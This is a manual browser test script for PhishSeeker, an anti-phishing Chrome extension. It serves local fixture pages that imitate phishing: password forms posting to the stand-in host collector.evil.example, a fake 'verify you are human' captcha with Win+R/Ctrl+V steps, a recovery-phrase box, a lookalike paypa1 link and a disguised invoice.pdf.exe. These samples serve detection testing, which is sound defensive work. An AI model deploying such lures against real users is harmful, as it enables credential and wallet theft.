"""Real-browser checks for PhishSeeker. Not part of CI (it needs Chrome); run it by hand.

    npm run build
    python extension/scripts/browser_check.py                       # checks extension/dist/chrome
    python extension/scripts/browser_check.py --ext /path/to/build  # checks another build

It starts a throwaway web server on localhost, loads the built extension into Chrome in headless mode
and checks things the unit tests cannot reach:

  1. A page that burns through several cheap DOM changes and then adds a real password form that posts
     to another site is still checked (finding PS-02).
  2. The hover badge shows for a real mouse hover and does not show for an event the page made up (PS-03).
  3. "Trust this site" stores the site and the next check reports it as trusted.
  4. The popup can still read a tab's result.
  5. A download named like a document but really a program is warned about (badge and popup list); an ordinary
     document download is not; trusted sites and the settings switch are respected. The extension never opens
     or reads the downloaded files.
  6. A page that never stops changing (a clock) and then adds a password form is still checked.
  7. A page that changes its address without reloading keeps its page warnings in the popup.
  8. A fake captcha added after the page loads, a wallet recovery phrase box and a card field on http are flagged;
     an article that only mentions the same words is not.
  9. An ordinary shared document link says "can't tell from the link" in the popup and on the badge, not a score.

Playwright and Chrome must be installed (pip install playwright; Chrome at /usr/bin/google-chrome,
or pass --chrome). Pages use made-up data only. Exit code 1 if anything fails.
"""

import argparse
import http.server
import socketserver
import sys
import tempfile
import threading
import time
from pathlib import Path

from playwright.sync_api import sync_playwright

PAGES = {
    # A decoy password field, several quiet DOM changes, then the real form that posts to another site.
    "/late-form": """<!doctype html><title>Sign in</title><input type="password" placeholder="decoy">
<script>
for (let i = 0; i < 6; i++) setTimeout(() => document.body.appendChild(document.createElement("div")), 1000 * i);
setTimeout(() => {
  const f = document.createElement("form");
  f.action = "https://collector.evil.example/p";
  f.method = "post";
  f.innerHTML = '<input type="password" name="p"><button>Go</button>';
  document.body.appendChild(f);
}, 7500);
</script>""",
    # A clock that changes the page all the time, then a password form that posts to another site.
    "/clock": """<!doctype html><title>Clock</title><p id="t"></p>
<script>
setInterval(() => { t.textContent = Date.now(); }, 300);
setTimeout(() => {
  const f = document.createElement("form");
  f.action = "https://collector.evil.example/p";
  f.innerHTML = '<input type="password" name="p">';
  document.body.appendChild(f);
}, 1500);
</script>""",
    # The same form from the start; the address changes after the first check.
    "/push": """<!doctype html><title>Push</title>
<form action="https://collector.evil.example/p"><input type="password" name="p"></form>
<script>setTimeout(() => history.pushState({}, "", "/push-moved"), 1500);</script>""",
    "/hover": """<!doctype html><title>Links</title><body style="margin:20px;font:16px sans-serif">
<p><a id="real" href="http://paypa1-verify.com/login">real hover target</a></p>
<p><a id="fake" href="http://paypa1-verify.com/signin">synthetic hover target</a></p>
</body>""",
    "/fake-captcha": """<!doctype html><title>Check</title><p>Loading</p>
<script>setTimeout(() => {
  const d = document.createElement("div");
  d.innerHTML = "<h2>Verify you are human</h2><p>Press Windows + R</p><p>Press Ctrl + V</p><p>Press Enter</p>";
  document.body.appendChild(d);
}, 3000);</script>""",
    "/wallet": """<!doctype html><title>Wallet</title><label for="w">Your secret recovery phrase</label><textarea id="w"></textarea>
<input autocomplete="cc-number">""",
    "/article": """<!doctype html><title>Tips</title><input type="search"><input type="text" placeholder="Your email">
<p>Windows + R opens Run and Ctrl + V pastes. Never type your recovery phrase into a website.</p>""",
    "/plain": "<!doctype html><title>Plain</title><p>hello</p>",
    "/downloads": """<!doctype html><title>Files</title><body>
<a id="bad" href="/files/invoice.pdf.exe" download>invoice</a>
<a id="good" href="/files/report.pdf" download>report</a></body>""",
}
FILES = {"/files/invoice.pdf.exe": b"MZ not a real program, just bytes", "/files/report.pdf": b"%PDF-1.4 not a real document"}
DANGER_RGB = (198, 40, 40)  # the badge colour for "dangerous" (content.js)


class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        path = self.path.split("?")[0]
        if path in FILES:
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", f'attachment; filename="{path.rsplit("/", 1)[1]}"')
            self.end_headers()
            self.wfile.write(FILES[path])
            return
        body = PAGES.get(path)
        self.send_response(200 if body else 404)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write((body or "not found").encode())

    def log_message(self, *args):
        pass


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


results = []


def check(name, ok, detail=""):
    results.append(ok)
    print(("PASS " if ok else "FAIL ") + name + (f" ({detail})" if detail else ""))


def badge_pixels(page):
    from PIL import Image
    import io

    img = Image.open(io.BytesIO(page.screenshot())).convert("RGB")
    return sum(1 for px in img.getdata() if px == DANGER_RGB)


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--ext", default=str(Path(__file__).resolve().parents[1] / "dist" / "chrome"))
    parser.add_argument("--chrome", default="/usr/bin/google-chrome")
    args = parser.parse_args()

    server = Server(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://localhost:{port}"

    with sync_playwright() as p, tempfile.TemporaryDirectory() as profile:
        ctx = p.chromium.launch_persistent_context(
            profile, executable_path=args.chrome, headless=True, viewport={"width": 900, "height": 500},
            args=[f"--disable-extensions-except={args.ext}", f"--load-extension={args.ext}", "--headless=new", "--no-sandbox"],
        )
        sw = ctx.service_workers[0] if ctx.service_workers else ctx.wait_for_event("serviceworker", timeout=15000)
        ext_id = sw.url.split("/")[2]

        # The extension has no "tabs" permission (by design), so tab URLs are hidden from it. Find a page's
        # tab id by comparing the set of tab ids before and after it is opened.
        tab_ids = {}

        def tab_ids_now():
            return set(sw.evaluate("chrome.tabs.query({}).then(ts => ts.map(t => t.id))"))

        def open_page(url):
            before = tab_ids_now()
            page = ctx.new_page()
            new = tab_ids_now() - before
            assert len(new) == 1, f"expected one new tab, got {new}"
            tab_ids[url] = new.pop()
            page.goto(url)
            return page

        def popup_result(tab_url):
            """Ask the worker for a tab's result the way the popup does (from the popup page)."""
            tid = tab_ids[tab_url]
            ext_page = ctx.new_page()
            ext_page.goto(f"chrome-extension://{ext_id}/popup/popup.html")
            result = ext_page.evaluate("([tabId, url]) => chrome.runtime.sendMessage({type: 'get-result', tabId, url})", [tid, tab_url])
            ext_page.close()
            return tid, result

        # 1. late password form
        url = f"{base}/late-form"
        page = open_page(url)
        page.wait_for_timeout(10000)
        _, result = popup_result(url)
        reasons = " | ".join(result["reasons"]) if result else ""
        check("a password form added after several quiet DOM changes is still checked",
              "different website" in reasons, "the cross-site form reason is present" if "different website" in reasons else f"reasons: {reasons[:120]}")
        page.close()

        # 6. a page that never stops changing
        url = f"{base}/clock"
        page = open_page(url)
        page.wait_for_timeout(5000)
        _, result = popup_result(url)
        check("a login form on a page that never stops changing is still checked",
              any("different website" in r for r in (result or {}).get("reasons", [])))
        page.close()

        # 7. address changed without a page load
        url = f"{base}/push"
        page = open_page(url)
        page.wait_for_timeout(3000)
        tab_ids[page.url] = tab_ids[url]
        _, result = popup_result(page.url)
        check("page warnings stay after the address changes without a reload",
              page.url.endswith("/push-moved") and any("different website" in r for r in (result or {}).get("reasons", [])))
        page.close()

        # 8. paste-a-command, recovery phrase and card field
        for path, wait, wanted in (("/fake-captcha", 6000, ["paste a command"]),
                                   ("/wallet", 1500, ["recovery phrase", "payment card"]), ("/article", 1500, [])):
            url = f"{base}{path}"
            page = open_page(url)
            page.wait_for_timeout(wait)
            _, result = popup_result(url)
            found = [w for w in ("paste a command", "recovery phrase", "payment card")
                     if any(w in r for r in (result or {}).get("reasons", []))]
            check(f"{path} raises {wanted or 'none of the new warnings'}", bool(result) and found == wanted, f"found {found}")
            page.close()

        # 2. hover badge, real and made-up
        page = open_page(f"{base}/hover")
        page.wait_for_timeout(500)
        before = badge_pixels(page)
        page.dispatch_event("#fake", "mouseover")  # made by page script: isTrusted is false
        page.wait_for_timeout(900)
        synthetic = badge_pixels(page)
        check("an event the page made up does not show the hover badge", synthetic == before, f"badge pixels {synthetic}")
        page.hover("#real")
        page.wait_for_timeout(1200)
        real = badge_pixels(page)
        check("a real hover shows the badge", real > before + 200, f"badge pixels {real}")
        page.screenshot(path=str(Path(tempfile.gettempdir()) / "phishseeker_hover.png"))
        page.close()

        # 9. a shared document link: the popup is asked about its address, nothing is opened on the internet
        shared = "https://docs.google.com/document/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms/edit"
        page = open_page(f"{base}/plain")
        tid = tab_ids[f"{base}/plain"]
        popup = ctx.new_page()
        popup.add_init_script(f"chrome.tabs.query = async () => [{{id: {tid}, url: {shared!r}}}];")
        popup.goto(f"chrome-extension://{ext_id}/popup/popup.html")
        popup.wait_for_timeout(2000)  # the worker waits up to a second for the page's own answer
        said = popup.inner_text("#level"), popup.inner_text("#score"), sw.evaluate(f"chrome.action.getBadgeText({{tabId: {tid}}})")
        check("a shared document link says it can't tell instead of a score", said == ("Can't tell from the link", "?", "?"), f"{said}")
        popup.screenshot(path=str(Path(tempfile.gettempdir()) / "phishseeker_unclear.png"))
        popup.close()
        page.close()

        # 3 and 4. popup reads a result, Trust stores the site and the next check says so
        url = f"{base}/plain"
        page = open_page(url)
        page.wait_for_timeout(1500)
        tid, result = popup_result(url)
        check("the popup can read a tab's result", bool(result) and "score" in result)

        popup = ctx.new_page()
        popup.add_init_script(f"chrome.tabs.query = async () => [{{id: {tid}, url: {url!r}}}];")
        popup.goto(f"chrome-extension://{ext_id}/popup/popup.html")
        popup.wait_for_selector("#allow:not([hidden])", timeout=5000)
        popup.click("#allow")
        popup.wait_for_timeout(500)
        allowlist = popup.evaluate("chrome.storage.sync.get('allowlist').then(s => s.allowlist)")
        check("Trust this site stores the site", "localhost" in (allowlist or []), f"allowlist {allowlist}")
        popup.close()

        page.reload()
        page.wait_for_timeout(1500)
        _, result = popup_result(url)
        check("after trusting, the site is reported as trusted", bool(result) and result["level"] == "allowlisted")
        page.close()

        # 5. downloads. Check 3 trusted localhost, and trusted sites are skipped, so start from an empty list.
        sw.evaluate("chrome.storage.sync.set({allowlist: []})")
        url = f"{base}/downloads"
        page = open_page(url)
        page.wait_for_timeout(1000)
        tid = tab_ids[url]
        with page.expect_download() as first:
            page.click("#bad")
        first.value.path()  # wait until the file has arrived
        page.wait_for_timeout(1500)
        with page.expect_download() as second:
            page.click("#good")
        second.value.path()
        page.wait_for_timeout(1500)

        ext_page = ctx.new_page()
        ext_page.goto(f"chrome-extension://{ext_id}/popup/popup.html")
        listed = ext_page.evaluate("chrome.runtime.sendMessage({type: 'get-downloads'})") or []
        # Playwright saves every download under a random name, so the extension also reads the link's own file name.
        bad = next((e for e in listed if e["name"] == "invoice.pdf.exe"), None)
        check("a document-named program is warned about", bool(bad) and bad["level"] == "dangerous"
              and any("Looks like a .pdf file but is really a program" in r for r in bad["reasons"]),
              f"warned: {[e['name'] for e in listed]}")
        others = [e for e in listed if e is not bad]
        about_file = [r for e in others for r in e["reasons"] if not r.startswith("The download link scores")]
        check("an ordinary document gets no warning about the file itself", not about_file, f"reasons: {about_file}")
        check("the warning keeps only the file name and host, not the link",
              bool(bad) and set(bad) == {"id", "name", "host", "level", "score", "reasons", "at"} and bad["host"] == "localhost"
              and "/files/" not in str(bad), str({k: v for k, v in (bad or {}).items() if k != "reasons"}))
        badge = ext_page.evaluate("([tabId]) => chrome.action.getBadgeText({tabId})", [tid])
        check("the tab in front shows a ! badge", badge == "!", f"badge {badge!r}")
        ext_page.evaluate("chrome.runtime.sendMessage({type: 'dismiss-downloads'})")
        after = ext_page.evaluate("chrome.runtime.sendMessage({type: 'get-downloads'})")
        badge = ext_page.evaluate("([tabId]) => chrome.action.getBadgeText({tabId})", [tid])
        check("Dismiss clears the list and the ! badge", after == [] and badge != "!", f"list {after}, badge {badge!r}")

        def download_bad_again():
            with page.expect_download() as info:
                page.click("#bad")
            info.value.path()
            page.wait_for_timeout(1500)
            return ext_page.evaluate("chrome.runtime.sendMessage({type: 'get-downloads'})") or []

        sw.evaluate("chrome.storage.sync.set({allowlist: ['localhost']})")
        check("downloads from a site you trust are not checked", download_bad_again() == [])
        sw.evaluate("chrome.storage.sync.set({allowlist: [], downloadChecks: false})")
        check("turning the setting off stops the checks", download_bad_again() == [])
        sw.evaluate("chrome.storage.sync.set({downloadChecks: true})")
        check("turning it back on resumes them", any(e["name"] == "invoice.pdf.exe" for e in download_bad_again()))
        ext_page.close()
        page.close()
        ctx.close()

    server.shutdown()
    ok = all(results)
    print("\n" + ("All checks passed." if ok else "Some checks failed."))
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
